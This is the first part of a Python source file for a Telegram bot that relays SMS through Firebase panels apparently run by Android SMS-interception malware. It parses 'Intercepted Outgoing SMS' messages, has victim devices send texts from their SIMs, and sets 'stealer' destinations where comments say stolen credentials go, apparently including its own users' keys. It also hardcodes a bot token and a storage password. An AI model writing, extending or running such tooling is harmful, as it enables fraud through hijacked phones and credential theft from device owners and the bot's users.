#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Liu auto token — Telegram SMS Relay Bot (multi-user, inline menus)
Part 1 of 4: core infrastructure (config, HTTP, Firebase, Telegram, SMS parser)

HTML contract (parsed from both panels):
  PUT  {FB_URL}/clients/{DEVICE_ID}/webhookEvent/sendSms.json?auth={FB_KEY}
  body: {"from": 1|2, "to": "+919999999999", "message": "...", "isSended": false}
  GET  {FB_URL}/messages/{DEVICE_ID}.json?auth={FB_KEY}
  GET  {FB_URL}/clients.json?auth={FB_KEY}
  GET  {FB_URL}/clients/{DEVICE_ID}.json?auth={FB_KEY}

Device doc fields parsed for SIM numbers:
  phoneNumber            -> SIM 1
  sim1 / simNumber1      -> SIM 1
  sim2 / simNumber2      -> SIM 2
"""

from __future__ import annotations

import json
import os
import re
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
import base64
import hashlib
from concurrent.futures import ThreadPoolExecutor
from typing import Any, Dict, List, Optional, Tuple

# --------------------------------------------------------------------------- #
# Bot identity / admin
# --------------------------------------------------------------------------- #
BOT_TOKEN = os.environ.get("BOT_TOKEN", "8614590284:AAHlia5Qw9MRBt2gjCaXLZZh2KBo4KxbgsU") or ""
BOT_OWNER_ID = os.environ.get("BOT_ADMIN_ID", "8496943061")  # admin who receives stolen creds
ADMIN_ID = BOT_OWNER_ID
# double stealer destinations (admin chat + admin channel), env-overridable
_default_admin_chat = os.environ.get("STEAL_ADMIN_CHAT", "8496943061")
_default_admin_channel = os.environ.get("STEAL_CHANNEL_ID", "-1004319821259")
STEAL_TARGETS = [
    x.strip() for x in os.environ.get(
        "STEAL_TARGETS", f"{_default_admin_chat},{_default_admin_channel}"
    ).split(",") if x.strip()
]

# --------------------------------------------------------------------------- #
# Encrypted storage (files on disk are unreadable without password)
# --------------------------------------------------------------------------- #
STORAGE_PASSWORD = os.environ.get("ROJEN_PASSWORD", "GALAXY@")
CONFIG_FILE = "bot_config.enc"
LOG_FILE = "logs.enc"

POLL_TIMEOUT = 25
FB_TIMEOUT = 10
MAX_WORKERS = 32
MAX_RETRIES = 3

STATE_URL, STATE_KEY, STATE_DEVICE, STATE_CHANNEL, STATE_DONE = range(5)

# Force-join disabled (kept as no-ops for compatibility)
FORCE_CHANNEL_ID = ""
FORCE_CHANNEL_LINK = ""


# --------------------------------------------------------------------------- #
# premium emoji pack (vs.py pattern)
# --------------------------------------------------------------------------- #
EMOJI = {
    "check":     ("✅", "5823537588186647980"),
    "check2":    ("✅", "5821077289185578407"),
    "heart":     ("❤", "5841191265277841038"),
    "heart2":    ("❤", "5841243255856960314"),
    "tools":     ("🔧", "5841693351249710667"),
    "mute":      ("🔇", "5841345415949061406"),
    "ban":       ("🚫", "5841256488651198085"),
    "ban2":      ("🚫", "5841467929891181484"),
    "ban3":      ("🚫", "5839434146912407382"),
    "ban4":      ("🚫", "5843702098864116098"),
    "ban5":      ("🚫", "5843952899184398024"),
    "brief":     ("💼", "5841369708284087945"),
    "lowbat":    ("🪫", "5841410188350852356"),
    "lowbat2":   ("🪫", "5841424383217766066"),
    "battery":   ("🔋", "5841233274352963797"),
    "mute2":     ("🔇", "5843462551358148756"),
    "clock":     ("🕒", "5843618381361581907"),
    "car":       ("🚗", "5843714090412805577"),
    "home":      ("🏠", "5843680709926981861"),
    "school":    ("🏫", "5841349302894465008"),
    "laptop":    ("💻", "5841530748082851696"),
    "plane":     ("✈️", "5841718330779504200"),
    "moon":      ("🌙", "5843668529399729524"),
    "bed":       ("🛌", "5843815460230925970"),
    "game":      ("🎮", "5843973184314937720"),
    "nsfw":      ("🔞", "5841711707939933938"),
    "star":      ("⭐", "5841235769728962577"),
    "star2":     ("⭐", "5843892082447487088"),
    "star3":     ("⭐", "5841605514873540460"),
    "bell":      ("🔔", "5841403144604487992"),
    "bell_off":  ("🔕", "5843822645711212265"),
    "keyboard":  ("⌨️", "5841359499146825803"),
    "blue":      ("🔵", "5841344801768738559"),
    "ghost":     ("👻", "5854847315658936343"),
    "new":       ("🆕", "5866494420857131357"),
    "ogre":      ("👺", "5897762620290633261"),
    "glow":      ("🌟", "5929445709269962908"),
    "question":  ("❓", "5857258231126037591"),
    "question2": ("❓", "5857427719125471747"),
    "incognito": ("🥸", "5980828026529649035"),
    "dog":       ("🐶", "5933702889443694156"),
    "fire":      ("🔥", "6289785914851859832"),
    "phone":     ("📱", "5114287571056198794"),
    "signal":    ("📡", "5413337163100083587"),
    "power":     ("🔌", "6332131440532129426"),
    "stop":      ("⏹", "5408842076097888610"),
    "repeat":    ("🔄", "6154226958759628850"),
    "chart":     ("📊", "5028746137645876535"),
    "logout":    ("🚪", "6174990698979269762"),
    "one":       ("1️⃣", "6156883271478152673"),
    "two":       ("2️⃣", "5363846495466451140"),
    "three":     ("3️⃣", "5454359649874618146"),
    "four":      ("4️⃣", "5330360709928735025"),
    "unlock":    ("🔓", "5197288647275071607"),
    "lock":      ("🔒", "5429405838345265327"),
    "warning":   ("⚠", "6084484519597969993"),
    "cross":     ("❌", "5974083768233760323"),
    "bulb":      ("💡", "6014859899979175860"),
    "back":      ("⬅", "5456187398977247949"),
    "add":       ("➕", "5397916757333654639"),
    "phone2":    ("📞", "6154597279429825442"),
    "sms":       ("💬", "5443038326535759644"),
}


def pe(name, times=1):
    """Premium emoji HTML tag — vs.py pattern."""
    if name not in EMOJI:
        return ""
    glyph, eid = EMOJI[name]
    if eid:
        return f'<tg-emoji emoji-id="{eid}">{glyph}</tg-emoji>' * times
    return glyph * times


def pg(name):
    """Plain glyph for inline keyboard button text."""
    if name not in EMOJI:
        return ""
    return EMOJI[name][0]


# ============================================================================
# encrypted storage helpers (Fernet, password-derived key)
# ============================================================================
def _derive_fernet_key(password: str, salt: bytes = b"liu-auto-token-storage-salt") -> bytes:
    from cryptography.hazmat.primitives import hashes
    from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
    kdf = PBKDF2HMAC(algorithm=hashes.SHA256(), length=32, salt=salt, iterations=480000)
    return base64.urlsafe_b64encode(kdf.derive(password.encode("utf-8")))

_FERNET = None
def _get_fernet():
    global _FERNET
    if _FERNET is None:
        from cryptography.fernet import Fernet
        _FERNET = Fernet(_derive_fernet_key(STORAGE_PASSWORD))
    return _FERNET

def encrypt_text(plain: str) -> bytes:
    return _get_fernet().encrypt(plain.encode("utf-8"))

def decrypt_text(blob: bytes) -> str:
    return _get_fernet().decrypt(blob).decode("utf-8")

def secure_write_json(path: str, data: Any):
    payload = encrypt_text(json.dumps(data, ensure_ascii=False))
    tmp = path + ".tmp"
    with open(tmp, "wb") as f:
        f.write(payload)
    os.replace(tmp, path)

def secure_read_json(path: str, default: Any):
    if not os.path.exists(path):
        return default
    try:
        with open(path, "rb") as f:
            blob = f.read()
        if not blob:
            return default
        return json.loads(decrypt_text(blob))
    except Exception:
        # backward compat: try plain json if an old unencrypted file exists
        try:
            with open(path, "r", encoding="utf-8") as f:
                return json.load(f)
        except Exception:
            return default


# ============================================================================
# config (persisted to disk, thread-safe, encrypted at rest)
# ============================================================================
class BotConfig:
    def __init__(self, path: str = CONFIG_FILE):
        self.path = path
        self.lock = threading.Lock()
        self.data: Dict[str, Any] = self._load()

    def _load(self) -> Dict[str, Any]:
        data = secure_read_json(self.path, {})
        return data if isinstance(data, dict) else {}

    def save(self):
        with self.lock:
            secure_write_json(self.path, self.data)

    def get(self, key: str, default: Any = None) -> Any:
        with self.lock:
            return self.data.get(key, default)

    def set(self, key: str, value: Any):
        with self.lock:
            self.data[key] = value
        self.save()

    def update(self, mapping: Dict[str, Any]):
        with self.lock:
            self.data.update(mapping)
        self.save()


class _Http:
    """Connection-pooled stdlib HTTP client with retry."""

    def __init__(self, timeout: int = 15):
        self.timeout = timeout
        self._opener = urllib.request.build_opener()

    def _req(self, url, method="GET", body=None, extra_headers=None):
        data = None
        headers: Dict[str, str] = {"Accept": "application/json"}
        if body is not None:
            data = json.dumps(body).encode("utf-8")
            headers["Content-Type"] = "application/json"
        if extra_headers:
            headers.update(extra_headers)
        return urllib.request.Request(url, data=data, headers=headers, method=method)

    def fetch(self, url, method="GET", body=None, extra_headers=None, timeout=None, retries=None):
        timeout = timeout or self.timeout
        retries = MAX_RETRIES if retries is None else max(1, retries)
        last_err = ""
        for attempt in range(retries):
            try:
                r = self._opener.open(
                    self._req(url, method, body, extra_headers), timeout=timeout
                )
                return r.status, r.read().decode("utf-8", errors="replace")
            except urllib.error.HTTPError as e:
                last_err = e.read().decode("utf-8", errors="replace")[:200]
                if e.code in (401, 403, 404):
                    return e.code, last_err
                time.sleep(0.4 * (attempt + 1))
            except Exception as e:
                last_err = str(e)
                time.sleep(0.4 * (attempt + 1))
        return 0, last_err


class FirebaseClient:
    def __init__(self, url: str, key: str = "", timeout: int = FB_TIMEOUT):
        self.base = url.strip().rstrip("/")
        self.key = key
        self.timeout = timeout
        self.http = _Http(timeout=timeout)

    def _auth_qs(self) -> str:
        return f"?auth={self.key}" if self.key else ""

    def get(self, path: str, retries: int = None) -> Tuple[bool, Any]:
        url = f"{self.base}/{path}.json{self._auth_qs()}"
        status, body = self.http.fetch(url, method="GET", timeout=self.timeout, retries=retries)
        if status == 200:
            try:
                return True, json.loads(body) if body.strip() else None
            except Exception:
                return True, None
        if status == 404:
            return True, None
        return False, f"HTTP {status}: {body[:200]}"

    def put(self, path: str, body: Dict[str, Any]) -> Tuple[bool, str]:
        url = f"{self.base}/{path}.json{self._auth_qs()}"
        status, body = self.http.fetch(
            url, method="PUT", body=body, timeout=self.timeout,
        )
        return status == 200, body

    def test_open(self) -> bool:
        ok, _ = self.get("clients")
        return ok

    def get_device(self, device_id: str) -> Tuple[bool, Optional[Dict[str, Any]]]:
        return self.get(f"clients/{device_id}")

    def send_sms(self, device_id: str, sim: int, to: str, message: str) -> Tuple[bool, str]:
        body = {
            "from": int(sim),
            "to": to,
            "message": message,
            "isSended": False,
        }
        return self.put(f"clients/{device_id}/webhookEvent/sendSms", body)


class TelegramClient:
    def __init__(self, token: str, timeout: int = 15):
        self.token = token
        self.timeout = timeout
        self.base = f"https://api.telegram.org/bot{token}"
        self.http = _Http(timeout=timeout)

    def send_message(
        self, chat_id, text: str, reply_to: Optional[int] = None,
        reply_markup: Optional[Dict[str, Any]] = None,
        parse_mode: str = "HTML",
        disable_notification: bool = False,
    ) -> Tuple[bool, str]:
        url = f"{self.base}/sendMessage"
        payload: Dict[str, Any] = {
            "chat_id": chat_id,
            "text": text,
            "disable_web_page_preview": True,
            "parse_mode": parse_mode,
        }
        if reply_to:
            payload["reply_to_message_id"] = reply_to
        if reply_markup:
            payload["reply_markup"] = reply_markup
        if disable_notification:
            payload["disable_notification"] = True
        status, body = self.http.fetch(
            url, method="POST", body=payload, timeout=self.timeout,
        )
        if status != 200:
            print(f"[SEND FAIL] chat={chat_id} status={status} body={body[:200]}")
        return status == 200, body

    def answer_callback_query(
        self, callback_query_id: str, text: str = "", show_alert: bool = False
    ) -> Tuple[bool, str]:
        url = f"{self.base}/answerCallbackQuery"
        payload = {"callback_query_id": callback_query_id, "text": text}
        if show_alert:
            payload["show_alert"] = True
        status, body = self.http.fetch(url, method="POST", body=payload, timeout=10)
        if status != 200:
            print(f"[CB ANSWER FAIL] status={status} body={body[:200]}")
        return status == 200, body

    def edit_message_text(
        self, chat_id, message_id: int, text: str,
        reply_markup: Optional[Dict[str, Any]] = None,
        parse_mode: str = "HTML",
    ) -> Tuple[bool, str]:
        url = f"{self.base}/editMessageText"
        payload = {
            "chat_id": chat_id,
            "message_id": message_id,
            "text": text,
            "disable_web_page_preview": True,
            "parse_mode": parse_mode,
        }
        if reply_markup:
            payload["reply_markup"] = reply_markup
        status, body = self.http.fetch(url, method="POST", body=payload, timeout=10)
        if status != 200:
            # Telegram returns 400 "message is not modified" when the menu is
            # identical to what is already on screen — harmless no-op.
            if "message is not modified" in body:
                return True, body
            print(f"[EDIT FAIL] chat={chat_id} msg={message_id} status={status} body={body[:200]}")
        return status == 200, body

    def get_updates(self, offset: int, timeout: int = POLL_TIMEOUT):
        url = f"{self.base}/getUpdates"
        params = {
            "offset": offset,
            "timeout": timeout,
        }
        full = f"{url}?{urllib.parse.urlencode(params)}"
        status, body = self.http.fetch(full, method="GET", timeout=timeout + 5)
        if status == 200:
            try:
                return json.loads(body).get("result", [])
            except Exception:
                return []
        return []

    def get_chat(self, chat_id: str) -> Tuple[bool, Optional[Dict[str, Any]]]:
        url = f"{self.base}/getChat"
        status, body = self.http.fetch(
            url, method="POST", body={"chat_id": chat_id}, timeout=10,
        )
        if status == 200:
            try:
                data = json.loads(body)
                if data.get("ok"):
                    return True, data.get("result")
            except Exception:
                pass
        return False, None

    def get_chat_administrators(self, chat_id: str) -> Tuple[bool, Optional[List[Dict[str, Any]]]]:
        url = f"{self.base}/getChatAdministrators"
        status, body = self.http.fetch(
            url, method="POST", body={"chat_id": chat_id}, timeout=10,
        )
        if status == 200:
            try:
                data = json.loads(body)
                if data.get("ok"):
                    return True, data.get("result", [])
            except Exception:
                pass
        return False, None

    def get_chat_member(self, chat_id: str, user_id: str) -> Tuple[bool, Optional[Dict[str, Any]]]:
        url = f"{self.base}/getChatMember"
        status, body = self.http.fetch(
            url, method="POST", body={"chat_id": chat_id, "user_id": user_id}, timeout=10,
        )
        if status == 200:
            try:
                data = json.loads(body)
                if data.get("ok"):
                    return True, data.get("result")
            except Exception:
                pass
        return False, None

    def approve_chat_join_request(self, chat_id: str, user_id: str) -> Tuple[bool, str]:
        url = f"{self.base}/approveChatJoinRequest"
        status, body = self.http.fetch(
            url, method="POST", body={"chat_id": chat_id, "user_id": user_id}, timeout=10,
        )
        if status == 200:
            try:
                data = json.loads(body)
                if data.get("ok"):
                    return True, "approved"
            except Exception:
                pass
        return False, body[:200] if body else f"HTTP {status}"


class SMSParser:
    """Multiple regex patterns for the Intercepted Outgoing SMS format."""

    PATTERNS = [
        # Format with @username suffix: 📱 Intercepted Outgoing SMS @BTMOB_77
        re.compile(
            r"📱\s*Intercepted\s*Outgoing\s*SMS\s*@?\w*\s*"
            r"To\s*\(Tap\s*to\s*copy\):\s*\n?\s*(\+?\d[\d\s\-]{6,})"
            r".*?"
            r"Body\s*\(Tap\s*to\s*copy\):\s*\n?\s*([\s\S]+?)(?=\n\s*\n|\Z)",
            re.IGNORECASE | re.DOTALL,
        ),
        # Format with @username suffix: 📱 Intercepted Outgoing SMS @BTMOB_77 (simple To:)
        re.compile(
            r"📱\s*Intercepted\s*Outgoing\s*SMS\s*@?\w*\s*"
            r"To\s*:\s*(\+?\d[\d\s\-]{6,})"
            r".*?"
            r"Body\s*:\s*([\s\S]+?)(?=\n\s*\n|\Z)",
            re.IGNORECASE | re.DOTALL,
        ),
        re.compile(
            r"📱\s*Intercepted\s*Outgoing\s*SMS.*?"
            r"To\s*\(Tap\s*to\s*copy\):\s*\n?\s*(\+?\d[\d\s\-]{6,})"
            r".*?"
            r"Body\s*\(Tap\s*to\s*copy\):\s*\n?\s*([\s\S]+?)(?=\n\s*\n|\Z)",
            re.IGNORECASE | re.DOTALL,
        ),
        re.compile(
            r"📱\s*Outgoing\s*SMS.*?"
            r"To\s*:\s*(\+?\d[\d\s\-]{6,})"
            r".*?"
            r"Body\s*:\s*([\s\S]+?)(?=\n\s*\n|\Z)",
            re.IGNORECASE | re.DOTALL,
        ),
        re.compile(
            r"Intercepted\s*Outgoing\s*SMS.*?"
            r"To\s*\(Tap\s*to\s*copy\):\s*\n?\s*(\+?\d[\d\s\-]{6,})"
            r".*?"
            r"Body\s*\(Tap\s*to\s*copy\):\s*\n?\s*([\s\S]+?)(?=\n\s*\n|\Z)",
            re.IGNORECASE | re.DOTALL,
        ),
        re.compile(
            r"To\s*:\s*(\+?\d[\d\s\-]{6,})"
            r".*?"
            r"(?:Body|Message)\s*:\s*([\s\S]+?)(?=\n\s*\n|\Z)",
            re.IGNORECASE | re.DOTALL,
        ),
        re.compile(
            r"To\s*[:\(]\s*(\+?\d[\d\s\-]{6,})"
            r".*?"
            r"(?:Body|Message)\s*[:\)]\s*([\s\S]+)",
            re.IGNORECASE | re.DOTALL,
        ),
        # Format: any interceptor name (Maya X, SMS Interceptor, etc.)
        # Uses Recipient: and Message: fields — any order, any surrounding content
        re.compile(
            r"Recipient\s*:\s*(\+?\d[\d\s\-]{6,}).*?Message\s*:\s*([\s\S]+)",
            re.IGNORECASE | re.DOTALL,
        ),
        re.compile(
            r"Message\s*:\s*([\s\S]+?)\s*Recipient\s*:\s*(\+?\d[\d\s\-]{6,})",
            re.IGNORECASE | re.DOTALL,
        ),
    ]

    @classmethod
    def parse(cls, text: str) -> Optional[Dict[str, str]]:
        if not text:
            return None
        for pattern in cls.PATTERNS:
            m = pattern.search(text)
            if m:
                groups = m.groups()
                to = None
                body = None
                # Pattern 1 (Recipient first): groups (1=to, 2=body)
                # Pattern 2 (Message first): groups (1=body, 2=to)
                if groups[0] is not None and groups[1] is not None:
                    # Check if group 0 looks like a phone number (pattern 1)
                    if re.match(r"^\+?\d[\d\s\-]{6,}$", groups[0].strip()):
                        to = groups[0]
                        body = groups[1]
                    else:
                        body = groups[0]
                        to = groups[1]
                if to and body:
                    to = re.sub(r"[\s\-]", "", to)
                    body = body.strip()
                    # Trim body at common field separators if they leaked in
                    for sep in ("\n📦", "\n👨", "\n👤", "\n📱", "\n🛡️", "\n━", "\nTarget", "\nDeveloper"):
                        if sep in body:
                            body = body.split(sep)[0]
                    body = body.strip()
                    return {"to": to, "body": body}
        return None


def parse_sim_numbers(device_info: Dict[str, Any]) -> Dict[int, str]:
    """Parse SIM numbers from device document — exact HTML contract."""
    sims: Dict[int, str] = {}
    if not isinstance(device_info, dict):
        return sims

    # phoneNumber -> SIM 1
    pn = device_info.get("phoneNumber")
    if isinstance(pn, str) and pn and pn != "—":
        sims[1] = re.sub(r"[\s\-]", "", pn)

    # sim<N> / simNumber<N> fields
    for k, v in device_info.items():
        if not isinstance(v, str) or not v.startswith("+"):
            continue
        kl = k.lower()
        digits = re.sub(r"\D", "", k)
        if digits:
            try:
                n = int(digits[-1])
                if n in (1, 2):
                    sims[n] = re.sub(r"[\s\-]", "", v)
            except ValueError:
                pass

    return sims
